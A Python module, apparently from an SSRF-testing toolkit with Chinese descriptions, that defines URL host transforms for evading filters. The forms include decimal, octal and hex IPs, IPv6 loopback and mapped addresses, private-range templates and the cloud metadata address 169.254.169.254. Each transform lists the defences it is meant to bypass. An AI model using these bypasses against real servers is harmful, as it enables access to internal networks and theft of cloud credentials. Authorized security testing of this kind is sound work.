"""Category A: IP representation transforms."""

from __future__ import annotations

from ..url_utils import (
    hex_octet,
    host_to_ipv4_int,
    int_to_ipv4,
    ipv4_octets,
    map_ipv4_host,
    octal_octet,
    parse_url,
    replace_host,
    shortest_ipv4,
)
from .base import Transform



class DecimalIP(Transform):
    id = "decimal_ip"
    name = "十进制整数 IP"
    category = "ip"
    description = "把点分十进制、八进制、十六进制或短写 IPv4 主机转换为 32 位十进制整数。"
    applicable_when = [
        "private_ip_blocked",
        "localhost_blocked",
        "metadata_blocked",
        "keyword_filter",
        "dot_filtered",
        "length_limit",
        "dns_rebind_blocked",
        "redirect_not_followed",
        "regex_waf",
    ]
    risk_note = "仅当服务端 URL 解析器支持 inet_aton 风格的单整数主机时有效；现代解析器可能先规范化再做黑名单校验。"
    example = "http://2130706433/"

    def apply(self, target: str) -> str:
        return map_ipv4_host(target, lambda value: str(value))


class OctalIP(Transform):
    id = "octal_ip"
    name = "八进制 IP"
    category = "ip"
    description = "将 IPv4 每个八位组写为八进制（带前导 0）。"
    applicable_when = [
        "private_ip_blocked",
        "keyword_filter",
        "metadata_blocked",
        "dns_rebind_blocked",
        "regex_waf",
    ]
    risk_note = "解析器需要按 inet_aton 规则识别前导 0 为八进制；部分现代解析器会直接拒绝含前导 0 的地址。"
    example = "http://0177.0.0.1/"

    def apply(self, target: str) -> str:
        def builder(value: int) -> str:
            return ".".join(octal_octet(part) for part in ipv4_octets(value))

        return map_ipv4_host(target, builder)


class HexIP(Transform):
    id = "hex_ip"
    name = "十六进制 IP"
    category = "ip"
    description = "首个八位组用十六进制表示，其余八位组保留十进制。"
    applicable_when = [
        "private_ip_blocked",
        "keyword_filter",
        "dot_filtered",
        "metadata_blocked",
        "dns_rebind_blocked",
        "regex_waf",
    ]
    risk_note = "依赖 inet_aton 对 0x 前缀的识别；端口、路径与查询原样保留。"
    example = "http://0x7f.0.0.1/"

    def apply(self, target: str) -> str:
        def builder(value: int) -> str:
            a, b, c, d = ipv4_octets(value)
            return f"{hex_octet(a)}.{b}.{c}.{d}"

        return map_ipv4_host(target, builder)


class MixedRadixIP(Transform):
    id = "mixed_radix_ip"
    name = "混合进制 IP"
    category = "ip"
    description = "把四个八位组分别写作十六进制、补零八进制、十进制、补零八进制。"
    applicable_when = ["private_ip_blocked", "keyword_filter", "metadata_blocked", "dns_rebind_blocked"]
    risk_note = "混合进制比统一进制更容易被严格解析器拒绝，适合作为解析差异探针。"
    example = "http://0x7f.00.0.01/"

    def apply(self, target: str) -> str:
        def builder(value: int) -> str:
            a, b, c, d = ipv4_octets(value)
            return f"{hex_octet(a)}.{b:02o}.{c}.{d:02o}"

        return map_ipv4_host(target, builder)


class DottedShortIP(Transform):
    id = "dotted_short_ip"
    name = "省略点短地址"
    category = "ip"
    description = "合并末尾八位组，生成尽量短的两段/三段/单段 IPv4 写法。"
    applicable_when = [
        "private_ip_blocked",
        "localhost_blocked",
        "keyword_filter",
        "length_limit",
        "metadata_blocked",
        "dns_rebind_blocked",
        "redirect_not_followed",
    ]
    risk_note = "例如 127.0.0.1 可写为 127.1；是否被接受取决于解析器对短 IPv4 形式的支持。"
    example = "http://127.1/"

    def apply(self, target: str) -> str:
        return map_ipv4_host(target, shortest_ipv4)


class IntegerShortIP(Transform):
    id = "integer_short_ip"
    name = "单整数短地址"
    category = "ip"
    description = "把整个 IPv4 地址压缩成单个 32 位整数主机名。"
    applicable_when = [
        "private_ip_blocked",
        "localhost_blocked",
        "keyword_filter",
        "dot_filtered",
        "length_limit",
        "metadata_blocked",
        "dns_rebind_blocked",
        "redirect_not_followed",
    ]
    risk_note = "与十进制整数 IP 的数值结果一致；保留为独立速查条目，便于按术语检索。"
    example = "http://2130706433/"

    def apply(self, target: str) -> str:
        return map_ipv4_host(target, lambda value: str(value))


class IPv6Loopback(Transform):
    id = "ipv6_loopback"
    name = "IPv6 回环"
    category = "ip"
    description = "将主机替换为 IPv6 回环地址 [::1]，保留端口与路径。"
    applicable_when = ["private_ip_blocked", "localhost_blocked", "dns_rebind_blocked"]
    risk_note = "仅在服务端监听 IPv6 回环时可达；部分黑名单只检查 IPv4 字符串。"
    example = "http://[::1]/"

    def apply(self, target: str) -> str:
        return replace_host(target, "::1")


class IPv6MappedIPv4(Transform):
    id = "ipv6_mapped_ipv4"
    name = "IPv6 映射 IPv4"
    category = "ip"
    description = "将 IPv4 主机写为 IPv4-mapped IPv6 地址 [::ffff:a.b.c.d]。"
    applicable_when = [
        "private_ip_blocked",
        "keyword_filter",
        "metadata_blocked",
        "dns_rebind_blocked",
        "regex_waf",
    ]
    risk_note = "要求解析器与底层网络同时支持 IPv4-mapped IPv6；部分语言库会直接拒绝或重新映射。"
    example = "http://[::ffff:127.0.0.1]/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority:
            return target
        value = host_to_ipv4_int(parsed.host)
        if value is None:
            return target
        return replace_host(target, f"::ffff:{int_to_ipv4(value)}")


class IPv6CompatibleIPv4(Transform):
    id = "ipv6_compatible_ipv4"
    name = "IPv6 兼容 IPv4"
    category = "ip"
    description = "将 IPv4 主机写为 IPv4-compatible IPv6 地址 [::a.b.c.d]。"
    applicable_when = ["private_ip_blocked", "keyword_filter", "regex_waf"]
    risk_note = "IPv4-compatible IPv6 已被现代标准废弃，只有旧解析器或旧网络栈可能接受。"
    example = "http://[::127.0.0.1]/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        if not parsed.has_authority:
            return target
        value = host_to_ipv4_int(parsed.host)
        if value is None:
            return target
        return replace_host(target, f"::{int_to_ipv4(value)}")


class IPv6Expanded(Transform):
    id = "ipv6_expanded"
    name = "IPv6 全展开"
    category = "ip"
    description = "将主机写为完全展开、无 :: 压缩的 IPv6 回环地址。"
    applicable_when = ["private_ip_blocked", "localhost_blocked", "keyword_filter"]
    risk_note = "可用于绕过只匹配 ::1 或 127.0.0.1 字面量的关键字规则；不改变端口与路径。"
    example = "http://[0:0:0:0:0:0:0:1]/"

    def apply(self, target: str) -> str:
        return replace_host(target, "0:0:0:0:0:0:0:1")


class IPv6ZoneID(Transform):
    id = "ipv6_zone_id"
    name = "IPv6 带 Zone ID"
    category = "ip"
    description = "把主机替换为带百分号编码 Zone ID 的链路本地地址 [fe80::1%25eth0]。"
    applicable_when = []
    risk_note = "链路本地地址与接口名高度依赖系统，通常会改变目标；仅用于验证 Zone ID 解析与过滤行为。"
    example = "http://[fe80::1%25eth0]/"

    def apply(self, target: str) -> str:
        return replace_host(target, "fe80::1%25eth0")


class OctalShortIP(Transform):
    id = "octal_short_ip"
    name = "八进制短地址"
    category = "ip"
    description = "把 IPv4 压缩为八进制两段形式，例如 127.0.0.1 变成 0177.1。"
    applicable_when = [
        "private_ip_blocked",
        "keyword_filter",
        "length_limit",
        "metadata_blocked",
        "dns_rebind_blocked",
        "redirect_not_followed",
    ]
    risk_note = "同时依赖短 IPv4 规则与八进制前缀；对域名的处理保持不变。"
    example = "http://0177.1/"

    def apply(self, target: str) -> str:
        def builder(value: int) -> str:
            high = value >> 24
            rest = value & 0xFFFFFF
            return f"{octal_octet(high)}.{rest:o}"

        return map_ipv4_host(target, builder)


class HexSingleIP(Transform):
    id = "hex_single_ip"
    name = "十六进制单段"
    category = "ip"
    description = "把整个 IPv4 地址写为单个 0x 前缀的十六进制整数。"
    applicable_when = [
        "private_ip_blocked",
        "keyword_filter",
        "dot_filtered",
        "length_limit",
        "metadata_blocked",
        "dns_rebind_blocked",
        "redirect_not_followed",
        "regex_waf",
    ]
    risk_note = "要求解析器识别单段十六进制主机；有些解析器只接受十进制整数。"
    example = "http://0x7f000001/"

    def apply(self, target: str) -> str:
        return map_ipv4_host(target, lambda value: f"0x{value:x}")


class LeadingZeroIP(Transform):
    id = "leading_zero_ip"
    name = "前导零 IP"
    category = "ip"
    description = "将 IPv4 每个八位组补足三位十进制，并保留前导零。"
    applicable_when = ["private_ip_blocked", "keyword_filter", "dns_rebind_blocked"]
    risk_note = "在 inet_aton 语义下前导 0 可能被解释成八进制，因此 127.000.000.001 在不同解析器中含义不同。"
    example = "http://127.000.000.001/"

    def apply(self, target: str) -> str:
        def builder(value: int) -> str:
            return ".".join(f"{part:03d}" for part in ipv4_octets(value))

        return map_ipv4_host(target, builder)


class ZeroAddressIP(Transform):
    id = "zero_address_ip"
    name = "全零地址"
    category = "ip"
    description = "将主机替换为 0.0.0.0。"
    applicable_when = ["localhost_blocked", "redirect_not_followed"]
    risk_note = "0.0.0.0 在不同系统和框架中可能被当作本机、通配地址或直接拒绝，需按目标栈验证。"
    example = "http://0.0.0.0/"

    def apply(self, target: str) -> str:
        return replace_host(target, "0.0.0.0")


class BroadcastAddressIP(Transform):
    id = "broadcast_ip"
    name = "广播地址"
    category = "ip"
    description = "将主机替换为 255.255.255.255。"
    applicable_when = ["private_ip_blocked"]
    risk_note = "广播地址通常不是有效的 HTTP 目标，更多用于验证地址校验缺失或特殊网络行为。"
    example = "http://255.255.255.255/"

    def apply(self, target: str) -> str:
        return replace_host(target, "255.255.255.255")


class Private10IP(Transform):
    id = "private_10_ip"
    name = "内网 10/8 模板"
    category = "ip"
    description = "将主机替换为 10.0.0.1，生成一个 RFC1918 内网目标。"
    applicable_when = ["private_ip_blocked", "redirect_not_followed"]
    risk_note = "目标地址是占位模板；请替换为授权范围内的实际主机。"
    example = "http://10.0.0.1/"

    def apply(self, target: str) -> str:
        return replace_host(target, "10.0.0.1")


class Private172IP(Transform):
    id = "private_172_ip"
    name = "内网 172.16/12 模板"
    category = "ip"
    description = "将主机替换为 172.16.0.1。"
    applicable_when = ["private_ip_blocked", "redirect_not_followed"]
    risk_note = "目标地址是占位模板；请替换为授权范围内的实际主机。"
    example = "http://172.16.0.1/"

    def apply(self, target: str) -> str:
        return replace_host(target, "172.16.0.1")


class Private192IP(Transform):
    id = "private_192_ip"
    name = "内网 192.168/16 模板"
    category = "ip"
    description = "将主机替换为 192.168.1.1。"
    applicable_when = ["private_ip_blocked", "redirect_not_followed"]
    risk_note = "目标地址是占位模板；请替换为授权范围内的实际主机。"
    example = "http://192.168.1.1/"

    def apply(self, target: str) -> str:
        return replace_host(target, "192.168.1.1")


class MetadataIP(Transform):
    id = "metadata_ip"
    name = "元数据地址变体"
    category = "ip"
    description = "将主机替换为云元数据链路本地地址 169.254.169.254。"
    applicable_when = ["metadata_blocked", "redirect_not_followed"]
    risk_note = "仅适用于 AWS、Azure 等使用 169.254.169.254 的环境；GCP、阿里云、腾讯云使用不同主机名或地址。"
    example = "http://169.254.169.254/"

    def apply(self, target: str) -> str:
        return replace_host(target, "169.254.169.254")


TRANSFORMS = [
    DecimalIP,
    OctalIP,
    HexIP,
    MixedRadixIP,
    DottedShortIP,
    IntegerShortIP,
    IPv6Loopback,
    IPv6MappedIPv4,
    IPv6CompatibleIPv4,
    IPv6Expanded,
    IPv6ZoneID,
    OctalShortIP,
    HexSingleIP,
    LeadingZeroIP,
    ZeroAddressIP,
    BroadcastAddressIP,
    Private10IP,
    Private172IP,
    Private192IP,
    MetadataIP,
]
